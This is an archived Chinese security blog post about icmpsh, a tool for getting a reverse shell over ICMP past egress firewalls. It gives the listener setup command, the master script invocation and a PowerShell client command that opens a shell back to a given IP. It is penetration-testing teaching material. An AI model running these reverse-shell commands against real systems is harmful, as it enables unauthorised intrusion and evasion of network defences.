---
title: icmppsh
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/icmpsh.html
published_at: '2018-12-01'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- windows
- ATT&CK
summary: 有时，网络管理员会使渗透测试人员的生活更加艰难。令人惊讶的是，他们中的一些确实使用防火墙来实现它们的意图！仅允许流量到已知的机器，端口和服务（入口过滤）以及设置强出口访问控制列表就是这些情况之一。在这种情况下，当您拥有内部网络或DMZ的机器部分时（例如，在Citrix分支机构或类似事件中），通过TCP获取反向shell...
license: 版权归原作者所有
content_hash: sha256:e3701af89759f339c0e67d7c200f6641bd364018cc71c21738629928c6d2cd60
---

> **原文标题**：icmppsh
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/icmpsh.html>
> **发布日期**：2018-12-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

有时，网络管理员会使渗透测试人员的生活更加艰难。令人惊讶的是，他们中的一些确实使用防火墙来实现它们的意图！仅允许流量到已知的机器，端口和服务（入口过滤）以及设置强出口访问控制列表就是这些情况之一。在这种情况下，当您拥有内部网络或DMZ的机器部分时（例如，在Citrix分支机构或类似事件中），通过TCP获取反向shell并不总是微不足道，而不是考虑绑定shell。

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/DFA76552F9AFB66D8FEA2EFD5430A913.jpg)

```stylus
sysctl -w net.ipv4.icmp_echo_ignore_all=1
```

<https://github.com/inquisb/icmpsh>
<https://www.blackhillsinfosec.com/how-to-c2-over-icmp/>
<https://github.com/inquisb/icmpsh>

```stylus
icmpsh_m.py 本机ip 目标ip
```

```stylus
Invoke-PowerShellIcmp -IPAddress 192.168.10.215
```
